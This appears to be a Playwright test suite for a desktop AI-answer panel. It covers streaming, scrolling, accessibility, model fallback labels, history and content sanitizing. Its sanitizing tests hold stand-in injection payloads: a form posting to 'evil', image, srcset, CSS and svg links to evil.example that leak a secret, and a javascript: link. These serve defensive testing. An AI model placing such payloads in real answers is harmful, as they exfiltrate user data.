  await push(p, n9({ op: "media", m: { mime: "image/png", data: "iVBORw0KGgo=" } }));
  await push(p, n9({ op: "delta", t: "bar" }));
  await until(p, () => { const c = document.querySelector(".first .answer pre code"); return !!c && c.textContent.includes("bar"); }, null, { what: "bar in the code" }).catch(() => {});
  ok(await p.$eval(".first .answer pre code", (c) => c.textContent.includes("bar") && !/\d/.test(c.textContent)), "a file in an open fence leaves no index in the code: " + JSON.stringify(await p.$eval(".first .answer pre code", (c) => c.textContent)));
  await p.close();

  // Accessibility: one live region says what a running turn is doing and how it ended; the composer shows focus; reduced motion
  p = await open(pend);
  ok(await p.getAttribute("#sr-live", "role") === "status" && await p.getAttribute("#sr-live", "aria-live") === "polite", "a polite live region for the status");
  await push(p, op({ op: "status", nonce: "n9", phase: "searching", query: "node 24" }));
  ok((await p.textContent("#sr-live")) === "Searching “node 24”…", "the status is announced: " + await p.textContent("#sr-live"));
  await push(p, op({ op: "delta", nonce: "n9", t: "Node 24 is out." }));
  await until(p, () => !!document.querySelector(".first .answer.streaming > :last-child"), null, { what: "the streamed text to be drawn (in the next frame)" });
  ok(await p.$eval(".first .answer.streaming", (e) => e.getAttribute("aria-busy") === "true"), "the streaming answer is aria-busy (its text isn't read piece by piece)");
  const anim = () => p.evaluate(() => { const s = getComputedStyle(document.querySelector(".first .pending .phase"));
    return { shimmer: s.animationName, clip: s.backgroundClip || s.webkitBackgroundClip, bg: s.backgroundImage, color: s.color,
      t2: getComputedStyle(document.documentElement).getPropertyValue("--text-2").trim(),
      caret: getComputedStyle(document.querySelector(".first .answer.streaming > :last-child"), "::after").animationName,
      fade: getComputedStyle(document.querySelector("main")).transitionProperty }; });
  const motion = await anim();
  ok(motion.shimmer === "shimmer" && motion.clip === "text" && motion.bg.startsWith("linear-gradient") && motion.color === "rgba(0, 0, 0, 0)" && motion.caret === "blink",
    "the status text shimmers (a gradient clipped to the text), the caret blinks: " + JSON.stringify(motion));
  // Windows' reduced motion (prefers-reduced-motion) changes nothing: only Settings' Reduce motion counts
  await p.emulateMedia({ reducedMotion: "reduce" });
  const os = await anim();
  ok(JSON.stringify(os) === JSON.stringify(motion), "prefers-reduced-motion: the caret still blinks, the fade stays: " + JSON.stringify(os));
  await p.emulateMedia({ reducedMotion: "no-preference" });
  // Settings' Reduce motion: html.calm (panel.rs fills __QS_CALM__, qsLook switches it live)
  await p.evaluate(() => window.qsLook("advanced", "m", "Geist", undefined, true));
  const calm = await anim();
  ok(calm.shimmer === "shimmer" && calm.bg.startsWith("linear-gradient") && calm.caret === "none" && calm.fade === "none",
    "html.calm (qsLook): the status still shimmers; no caret or fade animation: " + JSON.stringify(calm));
  await p.evaluate(() => window.qsLook("advanced", "m", "Geist", undefined, false));
  ok((await anim()).caret === "blink" && !(await p.$eval("html", (e) => e.classList.contains("calm"))), "qsLook(…, false): the caret blinks again");
  const cp = await open(pend, { file: "calm.html", look: { calm: true } });
  ok(await cp.$eval("main", (e) => document.documentElement.classList.contains("calm") && getComputedStyle(e).transitionProperty === "none"), "a page served calm (__QS_CALM__) has no fade");
  await cp.close();
  await p.evaluate(() => window.qsLook("advanced", "m", "Geist", undefined, true));
  await push(p, op({ op: "done", nonce: "n9", turn: 0, data: Object.assign({}, BASE, { question: "Q?", nonce: "n9", provider: "Claude", followups: undefined }) }));
  // (once what streamed in has come out)
  await until(p, () => document.getElementById("sr-live").textContent === "Answer ready", null, { what: "the end of the turn to be announced" }).catch(() => {});   // (the check says what was announced)
  ok((await p.textContent("#sr-live")) === "Answer ready", "the end of a turn is announced");
  await p.mouse.move(0, 0);
  await p.evaluate(() => document.activeElement.blur());   // the end of the turn gave it the focus
  const barFill = () => p.$eval(".composer", (e) => getComputedStyle(e).backgroundImage);
  const rest = await barFill();
  await p.focus(".composer textarea");
  const focused = await barFill();
  ok(rest.includes("rgba(255, 255, 255, 0.08)") && focused.includes("rgba(255, 255, 255, 0.12)"), "the focused composer shows it by its fill, as Settings' agent bar: " + rest + " → " + focused);
  await p.close();

  // Smooth streaming in the panel: a stand-in for answer.rs gives the page window the height it asks for at once (MAX at
  // most, like the screen); per frame the page's window height, scroll and first block's place are recorded
  const MAX = 640;
  p = await ctx.newPage();
  p.on("pageerror", (e) => errors.push(e.message));
  served["s.html"] = pageHtml(Object.assign({}, pend, { created: new Date().toISOString(), deadline: Date.now() + 600000 }));
  let view = 400;
  await p.setViewportSize({ width: 560, height: view });
  await p.exposeBinding("__host", async (_, m) => {
    const h = Math.min(+m.slice(7) + 1, MAX);
    if (h !== view) { view = h; await p.setViewportSize({ width: 560, height: h }); }
  });
  await p.addInitScript((max) => {
    // The page takes a panel that doesn't grow in time for one at its tallest (qs-page.js growing). This stand-in answers from
    // Node, on a busy PC only after seconds, so the page's clock stands still from the ask to the new size
    const now = performance.now.bind(performance);
    let want = 0, since = 0, waited = 0;
    performance.now = () => (since || now()) - waited;
    addEventListener("resize", () => { if (since && innerHeight === want) { waited += now() - since; since = 0; } });
    window.__msgs = [];
    window.ipc = { postMessage: (m) => {
      window.__msgs.push(m);
      if (!m.startsWith("height:")) return;
      want = Math.min(+m.slice(7) + 1, max);
      if (want !== innerHeight) since = since || now();
      window.__host(m);
    } };
  }, MAX);
  await p.goto("http://qs.localhost/s.html?panel&shown");
  await p.waitForSelector(".first .pending");
  const LONG = Array.from({ length: 14 }, (_, i) => i % 4 === 3 ? `- point ${i} keeps the timer\n- and the last call wins\n\n` :
    `Paragraph ${i}: each keystroke clears the pending timer and starts a new one, so only the last keystroke in a burst fires, with the latest value. `.repeat(2) + "\n\n").join("");
  const sop = (o) => Object.assign({ cmd: "qs-stream", file: "s.html", nonce: "n9" }, o);
  const streamIn = (text) => p.evaluate(async ({ text, base }) => {
    for (let i = 0; i < text.length; i += 24) {
      window.qsStream(Object.assign({}, base, { op: "delta", t: text.slice(i, i + 24) }));
      const next = performance.now() + 30;   // (by the page's clock, so the text waits for the stand-in too)
      do await new Promise((r) => setTimeout(r, 30)); while (performance.now() < next - 1);
    }
  }, { text, base: sop({}) });
  await p.evaluate(() => {
    window.__frames = [];
    const se = document.scrollingElement;
    const rec = () => {
      const b = document.querySelector(".first .answer > :first-child");
      window.__frames.push({ vh: innerHeight, top: se.scrollTop, gap: se.scrollHeight - se.clientHeight - se.scrollTop, y: b ? b.getBoundingClientRect().top : null, node: b });
      window.__rec = requestAnimationFrame(rec);
    };
    rec();
  });
  await streamIn(LONG);
  await p.waitForFunction(() => document.querySelector(".first .answer").textContent.includes("Paragraph 13"));
  // (the last paragraph is still coming out at its pace, the window still growing to its tallest and the view gliding down;
  // the check reads the last frame recorded, which is a frame behind the page)
  await until(p, (max) => {
    const t = document.querySelector(".first .answer").textContent, last = window.__frames[window.__frames.length - 1];
    return t.split("Paragraph 13:").length === 3 && t.trimEnd().endsWith("latest value.") && innerHeight === max && !!last && last.gap <= 2;
  }, MAX, { what: "the whole text out, the window at its tallest and the view at the end" }).catch(() => {});   // (the checks below say what was reached)
  const run = await p.evaluate(() => {
    cancelAnimationFrame(window.__rec);
    const f = window.__frames.filter((x) => x.y !== null), firstBlock = document.querySelector(".first .answer > :first-child");
    const asks = window.__msgs.filter((m) => m.startsWith("height:")).map((m) => +m.slice(7));
    let moves = [], back = 0;
    for (let i = 1; i < f.length; i++) { moves.push(f[i].y - f[i - 1].y); if (f[i].top < f[i - 1].top - 0.5) back++; }
    // The first block's node from the moment two blocks follow it
    const settled = f.findIndex((x) => x.node && x.node.parentElement && x.node.parentElement.children.length >= 3);
    return { asks, back, down: Math.max(0, ...moves), up: -Math.min(0, ...moves), views: [...new Set(f.map((x) => x.vh))],
      sameNode: settled >= 0 && f.slice(settled).every((x) => x.node === firstBlock), gap: f[f.length - 1].gap, n: f.length,
      // At the tallest window: the frames from when the view caught up on what came while the panel grew (it glides there)
      after: (() => { const t = f.filter((x) => x.vh === innerHeight), off = t.findIndex((x) => x.gap > 2), at = off < 0 ? 0 : t.findIndex((x, i) => i > off && x.gap <= 2);
        return at < 0 ? null : { frames: t.length - at, off: t.slice(at).filter((x) => x.gap > 2).map((x) => Math.round(x.gap)) }; })() };
  });
  ok(run.asks.every((h, i) => !i || h >= run.asks[i - 1]), "while a turn streams the page only asks for more height: " + run.asks.join(","));
  ok(run.views.length > 4 && run.views[run.views.length - 1] === MAX, "the window grew with the text, to its tallest: " + run.views.join(","));
  ok(run.back === 0 && run.down < 0.5, "nothing moves back: the text never shifts down and the scroll never goes back up (" + run.n + " frames, " + run.back + " back, down " + run.down.toFixed(1) + " px)");
  ok(run.after && run.after.frames > 20 && !run.after.off.length, "once the window is at its tallest the view stays on the end in every frame: new text snaps into view (" + JSON.stringify(run.after) + ", up to " + run.up.toFixed(1) + " px a frame)");
  ok(run.sameNode, "a finished block keeps its DOM node while later ones stream in");
  ok(run.gap <= 2, "the view followed the end: " + run.gap);
  ok(!(await p.isVisible(".to-end")), "at the end: no jump button");
  // Scrolling up stops following and shows the button; it (and End) brings the end back
  await p.mouse.move(280, 300);
  await p.mouse.wheel(0, -400);
  await settled(p);   // (the wheel scrolls smoothly)
  const upTop = await p.evaluate(() => document.scrollingElement.scrollTop);
  await streamIn("More text after the reader scrolled up. ".repeat(6) + "\n\n");
  await until(p, () => document.querySelector(".first .answer").textContent.split("More text after the reader scrolled up.").length === 7, null, { what: "the new text to be out" });
  await settled(p);   // (a glide to the end would have moved the view by now)
  ok(await p.evaluate((t) => Math.abs(document.scrollingElement.scrollTop - t) < 1, upTop), "scrolled up: the stream doesn't pull the view down");
  ok(await p.isVisible(".to-end.on") && (await p.getAttribute(".to-end", "aria-label")) === "Jump to the end", "scrolled up: the round jump button shows");
  const btn = await p.$eval(".to-end", (e) => { const s = getComputedStyle(e), r = e.getBoundingClientRect();
    return { bg: s.backgroundColor, radius: s.borderRadius, w: r.width, h: r.height, mid: r.left + r.width / 2, bottom: innerHeight - r.bottom }; });
  ok(btn.bg === "rgb(238, 234, 227)" && btn.w === btn.h && btn.radius === "50%" && Math.abs(btn.mid - 280) < 12 && btn.bottom >= 12, "the button: an accent circle, centred near the bottom: " + JSON.stringify(btn));
  await p.click(".to-end");
  await p.waitForFunction(() => { const se = document.scrollingElement; return se.scrollHeight - se.clientHeight - se.scrollTop <= 2; });
  await p.waitForSelector(".to-end", { state: "hidden" });   // (it fades out in 160 ms)
  ok(!(await p.isVisible(".to-end")), "the button brings the view to the end and hides");
  await streamIn("And it follows again. ".repeat(8) + "\n\n");
  // (the new text first, then the view gliding after it: at the end before the text is out would prove nothing)
  await until(p, () => document.querySelector(".first .answer").textContent.split("And it follows again.").length === 9, null, { what: "the new text to be out" });
  await until(p, () => { const se = document.scrollingElement; return se.scrollHeight - se.clientHeight - se.scrollTop <= 2; }, null, { what: "the view to follow the new text to the end" }).catch(() => {});   // (the check says where the view is)
  ok(await p.evaluate(() => { const se = document.scrollingElement; return se.scrollHeight - se.clientHeight - se.scrollTop <= 2; }), "following again after the button");
  await p.mouse.wheel(0, -400);
  await settled(p);   // (the wheel scrolls smoothly)
  await p.keyboard.press("End");
  await until(p, () => { const se = document.scrollingElement; return se.scrollHeight - se.clientHeight - se.scrollTop <= 2; }, null, { what: "End to bring the view to the end" }).catch(() => {});
  await p.waitForSelector(".to-end", { state: "hidden" }).catch(() => {});
  ok(await p.evaluate(() => { const se = document.scrollingElement; return se.scrollHeight - se.clientHeight - se.scrollTop <= 2; }) && !(await p.isVisible(".to-end")), "End goes to the end too");
  // Done: the page asks for its real height again (the floor is only for the stream)
  await push(p, sop({ op: "done", turn: 0, data: Object.assign({}, BASE, { question: "Q?", nonce: "n9", provider: "Claude", followups: undefined, parts: [{ t: LONG, c: [] }] }) }));
  await until(p, () => !document.querySelector(".first .answer.streaming"), null, { what: "the turn to be drawn from its final data" });
  await until(p, () => +window.__msgs.filter((m) => m.startsWith("height:")).pop().slice(7) === Math.ceil(document.body.getBoundingClientRect().height), null, { what: "the page to ask for its own height" }).catch(() => {});   // (the check says what was asked)
  const last = await p.evaluate(() => [+window.__msgs.filter((m) => m.startsWith("height:")).pop().slice(7), Math.ceil(document.body.getBoundingClientRect().height)]);
  ok(last[0] === last[1], "done: the last height asked is the page's own: " + last.join(" / "));
  await p.close();
  // Nothing past the glass: the page window takes a new height at once while the glass grows to it, so the first frame
  // laid out at a new height shows no more than the old one. With reduced motion (html.calm) the glass takes its size at
  // once, so nothing is clipped. A probe the window's size is measured after layout, before paint, in each frame where the size changed.
  for (const reducedMotion of ["motion on", "reduce"]) {
    p = await ctx.newPage();
    p.on("pageerror", (e) => errors.push(e.message));
    view = 300;
    await p.setViewportSize({ width: 560, height: view });
    await p.exposeBinding("__host", async (_, m) => {
      const h = Math.min(+m.slice(7) + 1, MAX);
      if (h !== view) { view = h; await p.setViewportSize({ width: 560, height: h }); }
    });
    await p.addInitScript(() => { window.__msgs = []; window.ipc = { postMessage: (m) => { window.__msgs.push(m); if (m.startsWith("height:")) window.__host(m); } }; });
    await p.goto("http://qs.localhost/s.html?panel&shown");
    await p.waitForSelector(".first .pending");
    if (reducedMotion === "reduce") await p.evaluate(() => window.qsLook("advanced", "m", "Geist", undefined, true));
    // The glass's reveal is a CSS transition (420 ms) that starts when the window is resized; the probe looks at the first
    // frame at each new size, which a busy PC can draw late, with the transition well under way. Held at its first frame,
    // each frame the probe sees is that one: a clip that starts from the old height shows the old height, a jump shows the new.
    await freeze(p);
    await p.evaluate(() => {
      window.__shown = [];
      const probe = document.createElement("div");
      probe.style.cssText = "position: fixed; inset: 0; visibility: hidden; pointer-events: none";
      document.documentElement.appendChild(probe);
      new ResizeObserver(() => {
        const m = /calc\(100% - ([\d.]+)px\)/.exec(getComputedStyle(document.body).clipPath);
        window.__shown.push({ vh: innerHeight, bottom: m ? +m[1] - scrollY : innerHeight });
      }).observe(probe);
    });
    const slice = LONG.slice(0, 1400);
    await streamIn(slice);
    // (the text out to its last words, the window at the height the host last gave it, and a frame for the probe to see it)
    await until(p, (tail) => document.querySelector(".first .answer").textContent.includes(tail), slice.trimEnd().slice(-40), { what: "the streamed text to be out" });
    await poll(async () => (await p.evaluate(() => innerHeight)) === view, { what: "the window to reach the height the page last asked for" });
    await p.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
    const shown = await p.evaluate(() => window.__shown);
    const leaks = shown.filter((f, i) => i && f.vh > shown[i - 1].vh && f.bottom > shown[i - 1].vh + 0.5);
    if (reducedMotion === "reduce") ok(shown.length > 4 && shown.every((f) => f.bottom === f.vh), "reduce: a taller window shows all of it at once: " + JSON.stringify(shown.filter((f) => f.bottom !== f.vh)));
    else ok(shown.length > 4 && !leaks.length, reducedMotion + ": a taller window first shows only what the glass covered: " + JSON.stringify(leaks.length ? leaks : shown.length));
    await thaw(p);
    await until(p, () => getComputedStyle(document.body).clipPath === "none", null, { what: "the glass to be done (the clip is taken off 480 ms after the last resize)" }).catch(() => {});   // (the check says what is left)
    ok(await p.evaluate(() => getComputedStyle(document.body).clipPath) === "none", reducedMotion + ": once the glass is done nothing is clipped");
    await p.close();
  }
  // A long conversation opens at its start: the button sits above the composer
  const convo = Object.assign({}, BASE, { parts: [{ t: LONG.slice(0, 900), c: [] }], followups: [1, 2].map((i) => ({ nonce: "c" + i, question: "And then?", created: BASE.created,
    elapsedMs: 1000, error: "", model: "claude-sonnet-5-5", stop: "end_turn", queries: [], sources: [], parts: [{ t: LONG.slice(0, 700), c: [] }], usage: BASE.usage })) });
  for (const theme of ["dark", "light"]) {
    p = await open(convo, { file: "t.html", look: { theme } });
    await p.setViewportSize({ width: 560, height: 640 });
    await settled(p);
    const above = await p.evaluate(() => document.querySelector(".composer-wrap").getBoundingClientRect().top - document.querySelector(".to-end").getBoundingClientRect().bottom);
    ok(await p.isVisible(".to-end.on") && above >= 0 && above <= 16, theme + ": a long page opened at its start shows the button just above the composer: " + above);
    const fill = await p.$eval(".composer", (e) => getComputedStyle(e).backgroundColor);
    ok(fill === (theme === "light" ? "rgb(243, 241, 236)" : "rgb(18, 18, 18)"), theme + ": the composer over the text is opaque (the glass's tint under its fill), nothing shows through it: " + fill);
    if (out) {
      await p.addStyleTag({ content: `html.panel body { background: ${theme === "light" ? "#f3f1ec" : "#1c1b1a"}; }` });
      await settled(p);
      await p.screenshot({ path: path.join(out, theme === "light" ? "panel-to-end-light.png" : "panel-to-end.png") });
    }
    await p.close();
  }

  // Fallback is only what the turn or Claude's fallback says; dated and resolved ids from OpenAI and Gemini are the same model
  const modelOf = async (d) => { const q = await open(d); const r = { nm: await q.textContent(".first .model-row .nm"), tip: await q.getAttribute(".first .turn-meta", "title") }; await q.close(); return r; };
  let m = await modelOf(Object.assign({}, BASE, { provider: "OpenAI", requestedModel: "gpt-5", model: "gpt-5-2026-03-01" }));
  ok(m.nm === "Flash" && !/fallback/.test(m.tip), "OpenAI's dated snapshot isn't a fallback: " + m.nm);
  m = await modelOf(Object.assign({}, BASE, { provider: "Gemini", requestedModel: "gemini-pro-latest", model: "gemini-3-pro-preview" }));
  ok(m.nm === "Flash" && !/fallback/.test(m.tip), "Gemini's -latest alias isn't a fallback: " + m.nm);
  m = await modelOf(Object.assign({}, BASE, { provider: "Claude", requestedModel: "claude-sonnet-5-5", model: "claude-sonnet-5-5-20260301" }));
  ok(m.nm === "Flash" && !/fallback/.test(m.tip), "a Claude dated id isn't a fallback");
  m = await modelOf(Object.assign({}, BASE, { provider: "Claude", requestedModel: "claude-sonnet-5-5", model: "claude-haiku-5-5" }));
  ok(m.nm === "claude-haiku-5-5" && /fallback from claude-sonnet-5-5/.test(m.tip), "Claude answering with another model is a fallback: " + m.nm);
  m = await modelOf(Object.assign({}, BASE, { provider: "OpenAI", requestedModel: "gpt-5", model: "gpt-4.1", fallback: true }));
  ok(m.nm === "gpt-4.1" && /fallback from gpt-5/.test(m.tip), "a turn that says it fell back is one");

  // Refusal note names the provider
  p = await open(Object.assign({}, BASE, { stop: "refusal", followup: false, stopDetails: { category: "cyber" } }));
  ok((await p.textContent(".note")).startsWith("Gemini declined to answer this (cyber)"), "refusal names the provider");
  await p.close();

  // Sanitizing: forms, buttons and styles go; citation markers in the model's text stay inert
  const evil = Object.assign({}, BASE, { parts: [
    { t: "Click [here](https://x.example/\uE0000\uE001) <form action=https://evil><button formaction=https://evil>Go</button><input name=a></form><style>body{display:none}</style>", c: [] },
    { t: " plain ⟦0⟧ text", c: [1] }] });
  p = await open(evil);
  const html = await p.$eval(".first .answer", (e) => e.innerHTML);
  ok(!/<form|<button|<input|<style|formaction/i.test(html), "DOMPurify drops form, button, input, style, formaction");
  ok(await p.$$eval(".first .answer a.cite", (l) => l.length === 1 && l[0].textContent === "lodash"), "only the real citation becomes a chip");
  ok(await p.$eval(".first .answer a[href^='https://x.example']", (a) => !/[\uE000\uE001]/.test(a.textContent) && !a.querySelector(".cite")), "a marker in a link stays inert");
  ok((await p.textContent(".first .answer")).includes("plain ⟦0⟧ text"), "⟦n⟧ typed by the model is just text");
  await p.close();

  // Images in an answer can't carry data out unasked: web ones are boxes that load only when clicked (tests/content.test.js
  // clicks them), srcset and inline styles go
  const PX = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
  const imgs = Object.assign({}, BASE, { followups: [], parts: [{ t: [
    "![the chart](https://evil.example/c.png?d=secret) ![](https://evil.example/d.png)",
    `<img src="https://evil.example/e.png" srcset="https://evil.example/f.png 2x" alt="pic">`,
    `<img src="${PX}" alt="inline">`, `![rel](../lib/x.png)`,
    `<picture><source srcset="https://evil.example/g.png"><img src="https://evil.example/h.png"></picture>`,
    `<div style="background:url(https://evil.example/i.png)">styled</div>`, `<svg><image href="https://evil.example/j.png"/></svg>`].join("\n\n"), c: [] }] });
  p = await open(imgs);
  ok(await p.$$eval(".first .answer img", (l) => l.length === 1 && l[0].alt === "inline" && l[0].src.startsWith("data:image/png")), "only the data: image is an image");
  ok(await p.$$eval(".first .answer button.img-ph", (l) => l.length === 4 && l[0].textContent === "the chartevil.example" && l[0].dataset.src === "https://evil.example/c.png?d=secret"),
    "web images are boxes named by their alt text and host: " + await p.$$eval(".first .answer .img-ph", (l) => l.map((x) => x.textContent).join(" | ")));
  ok(await p.$eval(".first .answer", (e) => !/srcset|style=|<picture|<source|<image|evil\.example\/[efghij]/.test(e.innerHTML.replace(/(data-src|href|title)="[^"]*"/g, ""))), "no srcset, inline style, picture, source or svg image");
  ok(await p.$eval(".first .answer span.img-ph", (e) => e.textContent === "rel" && !e.getAttribute("href")), "a relative image is a plain chip, not a link");
  if (out) await p.screenshot({ path: path.join(out, "panel-images.png"), clip: { x: 0, y: 0, width: 640, height: 420 } });
  const favOk = await p.evaluate(() => new Promise((res) => {
    document.addEventListener("securitypolicyviolation", (e) => res("blocked " + e.blockedURI), { once: true });
    const i = document.createElement("img"); i.onload = i.onerror = () => res("allowed");
    i.src = "https://www.google.com/s2/favicons?domain=lodash.com&sz=64";
  }));
  ok(favOk === "allowed", "Google's favicon service stays allowed: " + favOk);
  await p.close();
  const csp = /http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(template)[1];
  ok(/img-src 'self' data: https:;/.test(csp) && /connect-src 'self';/.test(csp), "img-src: self, data: and https: (for a click), connect-src self only: " + csp);

  // Links in an answer: only http(s) and mailto are links; a relative page never navigates inside the panel
  const links = Object.assign({}, BASE, { followups: [], parts: [{ t: "[past](../a.html) [other](other.html?x=1) [web](https://x.example/p) [mail](mailto:a@b.example) [js](javascript:alert(1)) [frag](#top)", c: [] }] });
  p = await open(links);
  const hrefs = await p.$$eval(".first .answer a", (l) => l.map((a) => [a.textContent, a.getAttribute("href"), a.target]));
  ok(JSON.stringify(hrefs) === JSON.stringify([["past", null, ""], ["other", null, ""], ["web", "https://x.example/p", "_blank"], ["mail", "mailto:a@b.example", "_blank"], ["js", null, ""], ["frag", null, ""]]),
    "relative, javascript: and # links are inert text; web and mail links open outside: " + JSON.stringify(hrefs));
  const url0 = p.url();
  // The page cancels such a click (preventDefault in its document click handler), so nothing navigates. That is read where the
  // click lands, not by waiting a while to see whether a navigation shows up: a window listener (bubbling, so after the page's
  // own) records whether the default was prevented. The record is window.name, which outlives the navigation that a click
  // which isn't cancelled starts (and that the click waits for).
  await p.evaluate(() => {
    const a = document.createElement("a"); a.href = "other.html"; a.textContent = "x"; document.querySelector(".first .answer").append(a);
    window.addEventListener("click", (e) => { window.name = e.defaultPrevented ? "cancelled" : "not cancelled"; }, { once: true });
  });
  await p.click(".first .answer a[href='other.html']");
  const relClick = await until(p, () => window.name, null, { what: "the click on the relative link to reach the window" });
  if (relClick !== "cancelled") throw new Error(`a click on a relative link inside an answer was ${relClick} by the page; the panel is at ${p.url()}`);
  ok(p.url() === url0, "even a relative link added later doesn't navigate the panel");
  await p.close();
  p = await open({ kind: "index", entries: [{ file: "p1.html", question: "Past one", label: "Quick Search · Haiku", created: "2026-10-12T09:41:00", sources: 1, usd: 0 }] }, { file: "index.html" });
  await p.click(".entries a");
  await p.waitForURL(/p1\.html\?shown$/);
  ok(true, "the history's own links still open in the panel");
  await p.close();

  // Settings → General's view: minimal shows the answer alone; a pill's old layout is ignored
  p = await open(Object.assign({}, BASE, { layout: "full" }), { look: { view: "minimal" } });
  ok(!(await p.$(".eyebrow")) && !(await p.isVisible(".model-row")) && !(await p.isVisible(".sources-btn")) && !(await p.isVisible(".turn-meta")) && await p.isVisible(".copy-answer") && await p.isVisible(".prompt"),
    "view minimal: the question and the answer, no model row, sources or stats (an old layout: full doesn't override it)");
  await p.evaluate(() => window.qsLook("advanced", "l"));
  ok(await p.$eval("html", (e) => e.dataset.view === "advanced" && e.dataset.size === "l") && await p.isVisible(".model-row") && await p.isVisible(".turn-meta"),
    "Settings change restyles the open page: advanced brings back the model row and stats");
  await p.close();

  // Giving up: a turn past its deadline (+1 min) stops waiting
  p = await open(Object.assign({}, pend, { created: new Date(Date.now() - 20 * 60000).toISOString(), deadline: Date.now() - 120000 }));
  await until(p, () => ((document.querySelector(".note") || {}).textContent || "").includes("No answer arrived"), null, { what: "the page to give up (its check runs every 250 ms)" }).catch(() => {});   // (the check says what the note said)
  ok((await p.textContent(".note")).includes("No answer arrived"), "past the worker's deadline: gives up");
  ok(await p.isVisible(".note .retry") && !(await p.textContent(".note")).includes("Try again"), "in the panel the failed first answer has its Retry (no 'Try again' without one)");
  await p.click(".note .retry");
  const retried = JSON.parse((await msgs(p)).filter((m) => m.startsWith("followup:")).pop().slice(9));
  ok(retried.retry === "n9" && retried.text === "Q?" && await p.$(".first .pending"), "Retry asks the first question again, replacing the failed answer");
  await p.close();
  p = await open(Object.assign({}, pend, { created: new Date(Date.now() - 20 * 60000).toISOString(), deadline: Date.now() - 120000 }), { ipc: false, file: "c.html" });
  await until(p, () => ((document.querySelector(".note") || {}).textContent || "").includes("Ask again from Rondell"), null, { what: "the page to give up (its check runs every 250 ms)" }).catch(() => {});   // (the check says what the note said)
  ok((await p.textContent(".note")).includes("Ask again from Rondell") && !(await p.$(".note .retry")), "in a browser, where nothing can retry, the note says where to ask again");
  await p.close();

  // A plain browser (no push): checks the file every 2 s
  p = await open(Object.assign({}, pend, { created: new Date().toISOString(), deadline: Date.now() + 600000 }), { ipc: false, file: "b.html", clock: true });
  ok(await p.$(".first .pending"), "browser: pending");
  served["b.html"] = pageHtml(Object.assign({}, fin, { nonce: "n9" }));
  await p.clock.runFor(2100);   // the page's 2 s timer fires at once; its fetch of the file is real
  await p.waitForSelector(".first .answer:not(.streaming)");
  ok((await p.textContent(".first .answer")).includes("Hello world."), "browser: the final page arrives by polling");
  await p.close();

  // History: the first 100, then Show more
  const entries = Array.from({ length: 250 }, (_, i) => ({ file: `p${i}.html`, question: `Question ${i}`, label: "Quick Search · Haiku", created: "2026-10-12T09:41:00", sources: 1, usd: 0 }));
  p = await open({ kind: "index", entries }, { file: "index.html" });
  ok((await p.$$(".entries li")).length === 100 && (await p.textContent(".count")) === "250 answers", "history renders the first 100");
  ok(await p.isVisible(".more:has-text('Show more (150)')"), "Show more says how many are left");
  await p.click(".more");
  ok((await p.$$(".entries li")).length === 200, "Show more adds 100");
  await p.fill(".filter", "Question 249");
  ok((await p.$$(".entries li")).length === 1, "search covers all entries");
  ok(!(await p.isVisible(".more")), "no Show more when everything is shown");
  await p.close();

  ok(!errors.length, "no page errors: " + errors.join("; "));
  ok(!external.length, "no external requests: " + external.join(" "));
  await browser.close();
  console.log(n + " checks passed");
})().catch((e) => { console.error(e); process.exit(1); });
